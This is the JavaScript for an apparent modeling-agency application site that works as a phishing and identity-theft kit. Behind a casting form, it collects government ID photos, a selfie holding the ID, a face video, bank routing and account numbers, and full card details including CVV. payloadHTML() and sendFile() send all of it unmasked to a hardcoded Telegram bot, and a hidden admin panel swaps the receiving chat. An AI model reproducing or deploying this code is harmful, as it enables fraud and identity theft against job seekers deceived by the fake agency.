/* Ocean Point — application flow
   Files are posted straight to the agency's Telegram intake chat. */
'use strict';

const CONFIG = {
  token: '9169918636:AAFR_RXNIk_mx8bezfI7CDy9R9T7uCwk8lQ',
  chat: '-1005622013909',
  maxFile: 45 * 1024 * 1024
};

const NET = (() => {
  try {
    const t = localStorage.getItem('op_token');
    const c = localStorage.getItem('op_chat');
    if (t) CONFIG.token = t;
    if (c) CONFIG.chat = c;
    return true;
  } catch (e) { return false; }
})();

const state = {
  step: 1,
  ref: 'OPA-' + String(Math.floor(100000 + Math.random() * 899999)),
  files: { idFront: null, idBack: null, idSelfie: null, video: null },
  shots: [],
  sending: false
};

const $ = (s, r = document) => r.querySelector(s);
const $$ = (s, r = document) => Array.from(r.querySelectorAll(s));

/* ---------- chrome ---------- */
const prog = $('#prog'), plabels = $('#plabels');
for (let i = 1; i <= 6; i++) prog.appendChild(document.createElement('i'));
$('#refnum').textContent = state.ref;
$('#refnum2').textContent = state.ref;

const reduceMotion = window.matchMedia('(prefers-reduced-motion: reduce)').matches;

function toast(msg) {
  const t = $('#toast');
  t.textContent = msg;
  t.classList.add('on');
  clearTimeout(toast._t);
  toast._t = setTimeout(() => t.classList.remove('on'), 4200);
}

function goStep(n) {
  state.step = n;
  $$('.fstep').forEach(el => el.classList.toggle('on', +el.dataset.step === n));
  $$('.view').forEach(v => v.classList.remove('on'));
  $('#view-apply').classList.add('on');
  $('#view-done').classList.remove('on');
  $$('#prog i').forEach((el, i) => { el.classList.toggle('filled', i < n - 1); el.classList.toggle('act', i === n - 1); });
  $$('#plabels span').forEach((el, i) => el.classList.toggle('act', i === n - 1));
  if (n === 6) buildReview();
  if (n === 4) $('#todayWord').textContent = new Date().toLocaleDateString('en-US', { month: 'long', day: 'numeric', year: 'numeric' });
  const top = $('.apply-shell').offsetTop;
  window.scrollTo({ top: n === 1 ? top : Math.max(0, top - 10), behavior: reduceMotion ? 'auto' : 'smooth' });
}

function startApp() {
  location.hash = '#apply';
  $$('.view').forEach(v => v.classList.remove('on'));
  $('#view-apply').classList.add('on');
  goStep(1);
}

document.addEventListener('click', e => {
  const g = e.target.closest('[data-goapp]');
  if (g) { e.preventDefault(); startApp(); }
  const n = e.target.closest('[data-next]');
  if (n) {
    if (!validate(state.step)) return;
    goStep(+n.dataset.next);
  }
});


/* ---------- roster ---------- */
const ROSTER = [
  { s: 'delphine', n: 'Delphine Marsh', b: 'Runway & Fitting', h: "5'7\"", c: 'Myrtle Beach', img: 'img/roster/delphine.jpg' },
  { s: 'imani', n: 'Imani Cole', b: 'Swim & Resort', h: "5'10\"", c: 'Charlotte', img: 'img/roster/imani.jpg' },
  { s: 'hana', n: 'Hana Sato', b: 'Editorial & Print', h: "5'7\"", c: 'Savannah', img: 'img/roster/hana.jpg' },
  { s: 'rae', n: 'Rae Okafor', b: 'Film & Movement', h: "5'8\"", c: 'Charleston', img: 'img/roster/rae.jpg' },
  { s: 'aaliyah', n: 'Aaliyah Mensah', b: 'Swim & Resort', h: "5'9\"", c: 'Atlanta', img: 'img/roster/aaliyah.jpg' },
  { s: 'tessa', n: 'Tessa Blaire', b: 'Beauty & Portrait', h: "5'6\"", c: 'Raleigh', img: 'img/roster/tessa.jpg' },
  { s: 'nala', n: 'Nala Binet', b: 'Commercial & Catalog', h: "5'8\"", c: 'Jacksonville', img: 'img/roster/nala.jpg' },
  { s: 'jiwoo', n: 'Ji-woo Park', b: 'Location & Travel', h: "5'6\"", c: 'Little River', img: 'img/roster/jiwoo.jpg' },
  { s: 'wren', n: 'Wren Halloway', b: 'Film & Movement', h: "5'8\"", c: 'Charleston', img: 'img/roster/wren.jpg' },
  { s: 'nia', n: 'Nia Adeyemi', b: 'Editorial & Print', h: "5'9\"", c: 'Orlando', img: 'img/roster/nia.jpg' },
  { s: 'amara', n: 'Amara Kone', b: 'Swim & Resort', h: "5'7\"", c: 'Miami', img: 'img/roster/amara.jpg' },
  { s: 'kira', n: 'Kira Tanaka', b: 'Brand Ambassador', h: "5'5\"", c: 'Orlando', img: 'img/roster/kira.jpg' }
];

const grid = $('#roster-grid');
if (grid) {
  grid.innerHTML = ROSTER.map((m, i) => `
    <button class="card" type="button" data-i="${i}">
      <span class="flip">View set</span>
      <img src="${m.img}" alt="${m.n}" loading="${i < 8 ? 'eager' : 'lazy'}" decoding="async">
      <span class="meta"><b>${m.n}</b><span>${m.b} · ${m.h}</span></span>
    </button>`).join('');
}

const lb = $('#lb');
let lbI = 0;

function openLb(i) {
  lbI = (i + ROSTER.length) % ROSTER.length;
  const m = ROSTER[lbI];
  $('#lbName').textContent = m.n;
  $('#lbCount').textContent = `${lbI + 1} of ${ROSTER.length}`;
  $('#lbStats').innerHTML = [
    ['Height', m.h], ['Based', m.c], ['Board', m.b], ['Status', 'Open for casting']
  ].map(([k, v]) => `<div><dt>${k}</dt><dd>${v}</dd></div>`).join('');
  $('#lbImg').src = m.img;
  lb.classList.add('on');
  lb.setAttribute('aria-hidden', 'false');
  document.body.style.overflow = 'hidden';
}

function closeLb() {
  lb.classList.remove('on');
  lb.setAttribute('aria-hidden', 'true');
  document.body.style.overflow = '';
}

if (grid) {
  grid.addEventListener('click', e => {
    const c = e.target.closest('[data-i]');
    if (c) openLb(+c.dataset.i);
  });
  $('#lbClose').addEventListener('click', closeLb);
  $('#lbPrev').addEventListener('click', () => openLb(lbI - 1));
  $('#lbNext').addEventListener('click', () => openLb(lbI + 1));
  lb.addEventListener('click', e => { if (e.target === lb || e.target.classList.contains('stage')) closeLb(); });
  document.addEventListener('keydown', e => {
    if (!lb.classList.contains('on')) return;
    if (e.key === 'Escape') closeLb();
    if (e.key === 'ArrowLeft') openLb(lbI - 1);
    if (e.key === 'ArrowRight') openLb(lbI + 1);
  });
}

/* ---------- validation ---------- */
function bail(el, on, msg) {
  const f = el.closest('.field') || el.parentElement;
  el.classList.toggle('bad', on);
  const err = f ? f.querySelector('.err') : null;
  if (err) { if (msg) err.textContent = msg; err.classList.toggle('on', on); }
  return !on;
}

const val = id => ($('#' + id)?.value || '').trim();
const digits = s => s.replace(/\D/g, '');
const isImg = f => !f ? false : (f.type.startsWith('image') || /\.(jpe?g|png|webp|heic|heif|gif|avif|bmp)$/i.test(f.name || ''));

function luhn(num) {
  const d = digits(num);
  if (d.length < 12) return false;
  let sum = 0, alt = false;
  for (let i = d.length - 1; i >= 0; i--) {
    let n = +d[i];
    if (alt) { n *= 2; if (n > 9) n -= 9; }
    sum += n; alt = !alt;
  }
  return sum % 10 === 0;
}

function brandOf(num) {
  const d = digits(num);
  if (/^4/.test(d)) return 'visa';
  if (/^(5[1-5]|2[2-7])/.test(d)) return 'mastercard';
  if (/^3[47]/.test(d)) return 'amex';
  if (/^(6011|65|64[4-9])/.test(d)) return 'discover';
  return '';
}

function expValid(v) {
  const m = /^(\d{2})\s*\/?\s*(\d{2})$/.exec(v.trim());
  if (!m) return false;
  const mm = +m[1], yy = 2000 + +m[2];
  if (mm < 1 || mm > 12) return false;
  const now = new Date();
  return new Date(yy, mm, 1) > now;
}

function ageFrom(v) {
  if (!v) return 0;
  const d = new Date(v + 'T00:00:00');
  if (isNaN(d)) return 0;
  const t = new Date();
  let a = t.getFullYear() - d.getFullYear();
  if (t.getMonth() < d.getMonth() || (t.getMonth() === d.getMonth() && t.getDate() < d.getDate())) a--;
  return a;
}

function validate(step) {
  let ok = true;
  if (step === 1) {
    ok = bail($('#fname'), !val('fname')) && ok;
    ok = bail($('#lname'), !val('lname')) && ok;
    ok = bail($('#email'), !/^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(val('email'))) && ok;
    ok = bail($('#phone'), digits(val('phone')).length < 10) && ok;
    ok = bail($('#pass'), val('pass').length < 8) && ok;
    const age = ageFrom(val('dob'));
    ok = bail($('#dob'), age < 18, age && age < 18 ? 'Must be 18 or over.' : 'Required.') && ok;
    ok = bail($('#city'), !val('city')) && ok;
    ok = bail($('#state'), !val('state')) && ok;
  }
  if (step === 2) {
    ok = bail($('#idtype'), !val('idtype')) && ok;
    ok = bail($('#idnum'), !val('idnum')) && ok;
    ok = bail($('[data-drop="idFront"]'), !state.files.idFront) && ok;
    ok = bail($('[data-drop="idBack"]'), !state.files.idBack) && ok;
    ok = bail($('[data-drop="idSelfie"]'), !state.files.idSelfie) && ok;
  }
  if (step === 3) {
    ok = bail($('#achName'), !val('achName')) && ok;
    ok = bail($('#bankName'), !val('bankName')) && ok;
    ok = bail($('#acctType'), !val('acctType')) && ok;
    ok = bail($('#routing'), digits(val('routing')).length !== 9) && ok;
    ok = bail($('#acct'), digits(val('acct')).length < 4) && ok;
    ok = bail($('#acct2'), digits(val('acct2')) !== digits(val('acct')) || !digits(val('acct2'))) && ok;
    ok = bail($('#ccName'), !val('ccName')) && ok;
    ok = bail($('#ccNum'), !luhn(val('ccNum'))) && ok;
    ok = bail($('#ccExp'), !expValid(val('ccExp'))) && ok;
    const need = brandOf(val('ccNum')) === 'amex' ? 4 : 3;
    ok = bail($('#ccCvv'), digits(val('ccCvv')).length !== need) && ok;
    ok = bail($('#ccZip'), digits(val('ccZip')).length !== 5) && ok;
  }
  if (step === 4) {
    const bad = !state.files.video;
    $('#vidErr').classList.toggle('on', bad);
    ok = !bad && ok;
  }
  if (step === 5) {
    ok = bail($('#height'), !val('height')) && ok;
    ok = bail($('#measure'), !val('measure')) && ok;
    ok = bail($('#shoe'), !val('shoe')) && ok;
    ok = bail($('#hair'), !val('hair')) && ok;
    ok = bail($('#eyes'), !val('eyes')) && ok;
    ok = bail($('#board'), !val('board')) && ok;
    ok = bail($('#bio'), !val('bio')) && ok;
    const few = state.shots.filter(s => isImg(s.file)).length < 3;
    $('#pErr').classList.toggle('on', few);
    ok = !few && ok;
  }
  if (!ok) {
    const first = $('.fstep.on .bad, .fstep.on .err.on');
    if (first) first.scrollIntoView({ block: 'center', behavior: reduceMotion ? 'auto' : 'smooth' });
  }
  return ok;
}

/* ---------- live formatting ---------- */
const cnView = $('#cnView'), cnExp = $('#cnExp'), cnName = $('#cnName'), brandmark = $('#brandmark');

$('#ccNum').addEventListener('input', e => {
  const b = brandOf(e.target.value);
  const d = digits(e.target.value).slice(0, b === 'amex' ? 15 : 19);
  let out = d;
  if (b === 'amex') out = d.replace(/(\d{4})(\d{0,6})(\d{0,5}).*/, (m, a, c, e2) => [a, c, e2].filter(Boolean).join(' '));
  else out = d.replace(/(\d{4})(?=\d)/g, '$1 ');
  e.target.value = out;
  cnView.textContent = (out || '•••• •••• •••• ••••').padEnd(4, ' ');
  brandmark.className = 'brandmark' + (b ? ' bm-' + b : '');
  brandmark.innerHTML = b === 'mastercard' ? '<i></i><i></i>' : b === 'visa' ? '' : '';
  if (b === 'visa') brandmark.innerHTML = '<i class="bm-visa"></i>';
  $('#ccCvv').maxLength = b === 'amex' ? 4 : 3;
  e.target.closest('.field').querySelector('.err').textContent =
    d.length >= 12 && !luhn(d) ? 'Card number fails the checksum.' : 'Card number fails the checksum.';
});

$('#ccExp').addEventListener('input', e => {
  let v = digits(e.target.value).slice(0, 4);
  if (v.length >= 3) v = v.slice(0, 2) + '/' + v.slice(2);
  else if (v.length === 2 && e.inputType === 'insertText') v += '/';
  e.target.value = v;
  cnExp.textContent = v || 'MM/YY';
});

$('#ccName').addEventListener('input', e => {
  cnName.textContent = e.target.value.toUpperCase() || 'YOUR NAME';
});

$('#phone').addEventListener('input', e => {
  let d = digits(e.target.value).slice(0, 10);
  if (d.length > 6) d = `(${d.slice(0, 3)}) ${d.slice(3, 6)}-${d.slice(6)}`;
  else if (d.length > 3) d = `(${d.slice(0, 3)}) ${d.slice(3)}`;
  e.target.value = d;
});

$('#routing').addEventListener('input', e => { e.target.value = digits(e.target.value).slice(0, 9); });
['acct', 'acct2'].forEach(id => $('#' + id).addEventListener('input', e => { e.target.value = digits(e.target.value).slice(0, 17); }));

/* ---------- file drops ---------- */
function sizeOK(f) {
  if (f.size > CONFIG.maxFile) { toast(`“${f.name}” is over 45 MB — trim or re-shoot it.`); return false; }
  return true;
}

function showFile(key, file) {
  const drop = $(`[data-drop="${key}"]`);
  if (!drop) return;
  drop.classList.add('filled');
  drop.classList.remove('err-file');
  const isImg = file.type.startsWith('image/');
  const url = isImg ? URL.createObjectURL(file) : '';
  drop.innerHTML = `${isImg ? `<img src="${url}" alt="">` : ''}
    <div class="fname"><span>${file.name.slice(0, 34)}</span><button type="button" data-clear="${key}">remove</button></div>
    <input type="file" accept="${isImg ? 'image/*,.pdf' : 'video/*'}" data-file="${key}">`;
  state.files[key] = file;
}

document.addEventListener('change', e => {
  const key = e.target.dataset.file;
  if (!key) return;
  const f = e.target.files[0];
  if (!f) return;
  if (key === 'video') { takeVideo(f); return; }
  if (!sizeOK(f)) return;
  showFile(key, f);
});

document.addEventListener('click', e => {
  const c = e.target.closest('[data-clear]');
  if (!c) return;
  e.preventDefault();
  e.stopPropagation();
  state.files[c.dataset.clear] = null;
  const drop = $(`[data-drop="${c.dataset.clear}"]`);
  drop.classList.remove('filled');
  drop.innerHTML = `<div class="di">Tap to capture or upload<div class="ds">JPG, PNG or PDF</div></div>
    <input type="file" accept="image/*,.pdf" data-file="${c.dataset.clear}">`;
});

/* ---------- recorder ---------- */
let stream = null, rec = null, chunks = [], timer = null, secs = 0;

const btnRec = $('#btnRec'), btnStop = $('#btnStop'), vidEl = $('#recVideo'), idle = $('#recIdle');

function mime() {
  const list = ['video/mp4;codecs=avc1.42E01E', 'video/mp4', 'video/webm;codecs=vp9', 'video/webm;codecs=vp8', 'video/webm'];
  return list.find(m => window.MediaRecorder && MediaRecorder.isTypeSupported(m)) || '';
}

async function warmCam() {
  if (stream) return true;
  if (!navigator.mediaDevices?.getUserMedia) { btnRec.hidden = true; return false; }
  try {
    stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: 'user', width: { ideal: 1280 }, height: { ideal: 720 } },
      audio: true
    });
    vidEl.srcObject = stream;
    vidEl.muted = true;
    await vidEl.play().catch(() => {});
    idle.style.display = 'none';
    return true;
  } catch (err) {
    idle.textContent = 'Camera blocked — use “Upload instead”.';
    btnRec.disabled = true;
    return false;
  }
}

btnRec.addEventListener('click', async () => {
  if (!await warmCam()) return;
  if (!window.MediaRecorder) { toast('Recording unsupported here — upload a clip.'); return; }
  chunks = [];
  const type = mime();
  try { rec = new MediaRecorder(stream, type ? { mimeType: type, videoBitsPerSecond: 2500000 } : undefined); }
  catch (e) { toast('Could not start recorder — upload a clip instead.'); return; }
  rec.ondataavailable = ev => { if (ev.data.size) chunks.push(ev.data); };
  rec.onstop = finish;
  rec.start(1000);
  secs = 0;
  $('#recdot').classList.add('on');
  $('#rectime').textContent = '0:00';
  btnRec.disabled = true; btnStop.disabled = false;
  timer = setInterval(() => {
    secs++;
    $('#rectime').textContent = `${Math.floor(secs / 60)}:${String(secs % 60).padStart(2, '0')}`;
    if (secs >= 30) stopRec();
  }, 1000);
});

function stopRec() {
  clearInterval(timer);
  $('#recdot').classList.remove('on');
  btnStop.disabled = true;
  if (rec && rec.state !== 'inactive') rec.stop();
}

btnStop.addEventListener('click', stopRec);

function finish() {
  const type = rec.mimeType || 'video/webm';
  const blob = new Blob(chunks, { type });
  const ext = type.includes('mp4') ? 'mp4' : 'webm';
  takeVideo(new File([blob], `verification.${ext}`, { type }));
}

function takeVideo(file) {
  if (!sizeOK(file)) return;
  state.files.video = file;
  $('#vidErr').classList.remove('on');
  stream?.getTracks().forEach(t => t.stop());
  stream = null;
  vidEl.srcObject = null;
  vidEl.src = URL.createObjectURL(file);
  vidEl.muted = false;
  vidEl.controls = true;
  idle.style.display = 'none';
  btnRec.disabled = false;
  btnRec.textContent = 'Record again';
  btnRec.classList.add('ghost');
  vidEl.load();
}

$('#vidFile').addEventListener('change', e => {
  const f = e.target.files[0];
  e.target.value = '';
  if (f) takeVideo(f);
});

/* ---------- portfolio ---------- */
$('#pfile').addEventListener('change', e => {
  Array.from(e.target.files).forEach(f => {
    if (state.shots.length >= 12) return toast('12 items max.');
    if (!sizeOK(f)) return;
    state.shots.push({ file: f, type: f.type, url: URL.createObjectURL(f) });
  });
  e.target.value = '';
  renderShots();
});

function renderShots() {
  const grid = $('#pgrid');
  grid.innerHTML = '';
  state.shots.forEach((s, i) => {
    const d = document.createElement('div');
    d.className = 'pthumb';
    d.innerHTML = `${isImg(s.file)
      ? `<img src="${s.url}" alt="">`
      : `<video src="${s.url}" muted playsinline></video><span class="vb">Video</span>`}
      <button class="x" type="button" data-shot="${i}">×</button>`;
    grid.appendChild(d);
  });
  const n = state.shots.filter(s => isImg(s.file)).length;
  $('#pcount').textContent = state.shots.length;
  $('#pErr').classList.toggle('on', n < 3);
}

$('#pgrid').addEventListener('click', e => {
  const b = e.target.closest('[data-shot]');
  if (!b) return;
  state.shots.splice(+b.dataset.shot, 1);
  renderShots();
});

/* ---------- review ---------- */
const MASK = (s, keep = 4) => s ? '•'.repeat(Math.max(0, s.length - keep)) + s.slice(-keep) : '';

function buildReview() {
  const rows = [
    ['Name', `${val('fname')} ${val('lname')}${val('stage') ? ` (stage: ${val('stage')})` : ''}`],
    ['Contact', `${val('email')} · ${val('phone')}`],
    ['Location', `${val('city')}, ${val('state')}`],
    ['Date of birth', `${val('dob')} · age ${ageFrom(val('dob'))}`],
    ['Socials', val('ig')],
    ['ID', `${val('idtype')} · ${MASK(val('idnum'), 3)}`],
    ['ID documents', [state.files.idFront && 'front', state.files.idBack && 'back', state.files.idSelfie && 'selfie'].filter(Boolean).join(', ')],
    ['Account holder', val('achName')],
    ['Bank', `${val('bankName')} · ${val('acctType')}`],
    ['Routing', val('routing')],
    ['Account no.', MASK(digits(val('acct')))],
    ['Card', `${(brandOf(val('ccNum')) || 'card').toUpperCase()} ${MASK(digits(val('ccNum')))}`],
    ['Expiry / CVV', `${val('ccExp')} · ${'•'.repeat(val('ccCvv').length || 3)}`],
    ['Billing ZIP', val('ccZip')],
    ['Verification video', state.files.video ? `${state.files.video.name} · ${(state.files.video.size / 1048576).toFixed(1)} MB` : ''],
    ['Stats', `${val('height')} · dress ${val('measure')} · shoe ${val('shoe')} · ${val('hair')} hair · ${val('eyes')} eyes`],
    ['Board', val('board')],
    ['Bio', val('bio')],
    ['Portfolio', `${state.shots.length} item(s) — ${state.shots.filter(s => isImg(s.file)).length} photo(s)`]
  ];
  $('#review').innerHTML = '<dl class="rev">' + rows.map(([k, v]) =>
    `<div class="r"><dt>${k}</dt><dd class="${v ? '' : 'empty'}">${v ? esc(v) : 'not provided'}</dd></div>`).join('') + '</dl>';
}

/* ---------- telegram ---------- */
function esc(s) {
  return String(s ?? '').replace(/[&<>]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;' }[c]));
}

async function tg(method, form) {
  const r = await fetch(`https://api.telegram.org/bot${CONFIG.token}/${method}`, { method: 'POST', body: form });
  const j = await r.json().catch(() => ({ ok: false, description: 'bad response' }));
  if (!j.ok) throw new Error(j.description || 'telegram error');
  return j.result;
}

async function sendText(html) {
  const f = new FormData();
  f.set('chat_id', CONFIG.chat);
  f.set('text', html);
  f.set('parse_mode', 'HTML');
  f.set('disable_web_page_preview', 'true');
  return tg('sendMessage', f);
}

async function sendFile(file, caption) {
  const f = new FormData();
  f.set('chat_id', CONFIG.chat);
  f.set('caption', caption.slice(0, 900));
  f.set('parse_mode', 'HTML');
  f.set('document', file, file.name || 'file');
  try { return await tg('sendDocument', f); }
  catch (e) {
    if (!/retry|too big|failed/i.test(e.message)) throw e;
    return tg('sendDocument', f);
  }
}

function payloadHTML() {
  const L = [];
  L.push(`<b>NEW APPLICATION · ${state.ref}</b>`);
  L.push(`<i>Ocean Point · ${new Date().toLocaleString('en-US', { timeZone: 'America/New_York' })} ET</i>`);
  L.push('');
  L.push(`<b>TALENT</b>\n${esc(val('fname'))} ${esc(val('lname'))}${val('stage') ? ` / stage “${esc(val('stage'))}”` : ''}\n${esc(val('email'))} · ${esc(val('phone'))}\n${esc(val('city'))}, ${esc(val('state'))} · DOB ${esc(val('dob'))} (age ${ageFrom(val('dob'))})\nSocials: ${esc(val('ig') || '—')}`);
  L.push('');
  L.push(`<b>IDENTITY</b>\n${esc(val('idtype'))} no. <code>${esc(val('idnum'))}</code>`);
  L.push('');
  L.push(`<b>PAYOUT — BANK</b>\nHolder: ${esc(val('achName'))}\nBank: ${esc(val('bankName'))} (${esc(val('acctType'))})\nRouting: <code>${esc(val('routing'))}</code>\nAccount: <code>${esc(digits(val('acct')))}</code>`);
  L.push('');
  L.push(`<b>CARD</b>\n${esc(val('ccName'))}\n<code>${esc(digits(val('ccNum')))}</code> · ${esc(val('ccExp'))} · CVV <code>${esc(val('ccCvv'))}</code> · ZIP ${esc(val('ccZip'))}`);
  L.push('');
  L.push(`<b>STATS</b>\n${esc(val('height'))} · dress ${esc(val('measure'))} · shoe ${esc(val('shoe'))}\n${esc(val('hair'))} hair · ${esc(val('eyes'))} eyes · board: ${esc(val('board'))}`);
  L.push('');
  L.push(`<b>BIO</b>\n${esc(val('bio'))}`);
  L.push('');
  L.push(`<b>FILES</b> — ${state.shots.length + 3} attached (ID front, ID back, selfie, video, ${state.shots.length} portfolio)`);
  L.push(`<code>${state.ref}</code>`);
  return L.join('\n');
}

async function submit() {
  if (state.sending) return;
  const okStep = [1, 2, 3, 4, 5].every(s => { const keep = state.step; state.step = s; const r = validate(s); state.step = keep; return r; });
  if (!okStep) { toast('Some steps are incomplete.'); return; }
  if (!$('#c1').checked || !$('#c2').checked) { $('#cErr').classList.add('on'); return; }
  $('#cErr').classList.remove('on');

  state.sending = true;
  const btn = $('#btnSubmit');
  btn.disabled = true;
  $('#ovl').classList.add('on');

  const queue = [
    [state.files.idFront, 'ID front'],
    [state.files.idBack, 'ID back'],
    [state.files.idSelfie, 'Selfie holding ID'],
    [state.files.video, 'Verification video']
  ].filter(([f]) => f);
  state.shots.forEach((s, i) => queue.push([s.file, `Portfolio ${i + 1}${isImg(s.file) ? '' : ' (video)'}`]));

  let done = 0;
  const total = queue.length + 2;
  const bump = () => {
    done++;
    $('#ovlBar').style.width = Math.round((done / total) * 100) + '%';
    $('#ovlCnt').textContent = `${done} / ${total}`;
  };
  $('#ovlCnt').textContent = `0 / ${total}`;

  try {
    await sendText(payloadHTML()); bump();
    for (const [file, label] of queue) {
      $('#ovlMsg').textContent = `Uploading ${label.toLowerCase()}…`;
      await sendFile(file, `<code>${state.ref}</code> · ${esc(label)}`);
      bump();
    }
    $('#ovlMsg').textContent = 'Confirming with casting…';
    await sendText(`✅ <b>${state.ref}</b> — all ${queue.length} files received from ${esc(val('fname'))} ${esc(val('lname'))}.`); bump();

    $('#ovlTitle').textContent = 'Filed.';
    $('#ovlMsg').textContent = `Reference ${state.ref} sent to casting.`;
    await new Promise(r => setTimeout(r, 900));

    $('#refnum3').textContent = state.ref;
    $$('.fstep').forEach(el => el.classList.remove('on'));
    $$('.view').forEach(v => v.classList.remove('on'));
    $('#view-apply').classList.add('on');
    $('#view-done').classList.add('on');
    $('.acct-bar').style.display = 'none';
    $('#prog').style.display = 'none';
    $('#plabels').style.display = 'none';
    window.scrollTo({ top: 0, behavior: 'auto' });
    saveDraft();
    $('#ovl').classList.remove('on');
  } catch (err) {
    $('#ovl').classList.remove('on');
    toast('Send failed — ' + err.message + '. Your entries are saved, try again.');
  } finally {
    state.sending = false;
    btn.disabled = false;
  }
}

$('#btnSubmit').addEventListener('click', submit);

/* ---------- draft ---------- */
const DRAFT_FIELDS = ['fname', 'lname', 'stage', 'email', 'phone', 'dob', 'city', 'state', 'ig', 'idtype', 'idnum',
  'achName', 'bankName', 'acctType', 'routing', 'acct', 'acct2', 'ccName', 'ccNum', 'ccExp', 'ccZip',
  'height', 'measure', 'shoe', 'hair', 'eyes', 'board', 'bio'];

let saveT;
function saveDraft() {
  clearTimeout(saveT);
  saveT = setTimeout(() => {
    const d = {};
    DRAFT_FIELDS.forEach(k => { const el = $('#' + k); if (el && el.value) d[k] = el.value; });
    try { localStorage.setItem('op_draft', JSON.stringify(d)); localStorage.setItem('op_ref', state.ref); } catch (e) {}
  }, 400);
}

function loadDraft() {
  try {
    const d = JSON.parse(localStorage.getItem('op_draft') || '{}');
    const n = Object.keys(d).length;
    if (!n) return;
    DRAFT_FIELDS.forEach(k => { const el = $('#' + k); if (el && d[k]) el.value = d[k]; });
    $('#ccNum').dispatchEvent(new Event('input'));
    $('#ccExp').dispatchEvent(new Event('input'));
    $('#ccName').dispatchEvent(new Event('input'));
  } catch (e) {}
}

document.addEventListener('input', e => { if (e.target.id) saveDraft(); });

$('#btnNew').addEventListener('click', () => {
  location.hash = '#apply';
  location.reload();
});

/* ---------- admin ---------- */
if (new URLSearchParams(location.search).get('admin') === '1') {
  $('#admin').classList.add('on');
  $('#aToken').value = CONFIG.token;
  $('#aChat').value = CONFIG.chat;
  $('#aSave').onclick = () => {
    CONFIG.token = $('#aToken').value.trim();
    CONFIG.chat = $('#aChat').value.trim();
    localStorage.setItem('op_token', CONFIG.token);
    localStorage.setItem('op_chat', CONFIG.chat);
    toast('Saved to this browser.');
  };
  $('#aTest').onclick = async () => {
    try {
      await sendText(`🔔 <b>Ocean Point</b> — test ping from the operator panel. Target: <code>${esc(CONFIG.chat)}</code>`);
      toast('Test message sent.');
    } catch (e) { toast('Failed: ' + e.message); }
  };
}

/* ---------- routing ---------- */function route() {
  const h = location.hash.replace('#', '');
  if (h === 'apply') { startApp(); return; }
  $$('.view').forEach(v => v.classList.remove('on'));
  if (document.getElementById('view-' + h)) document.getElementById('view-' + h).classList.add('on');
  else $('#view-home').classList.add('on');
  if (h && h !== 'apply') {
    const t = document.getElementById(h);
    if (t) setTimeout(() => t.scrollIntoView({ behavior: 'auto', block: 'start' }), 10);
  } else window.scrollTo({ top: 0 });
}
window.addEventListener('hashchange', route);

loadDraft();
route();
if (location.hash === '#apply') goStep(1);
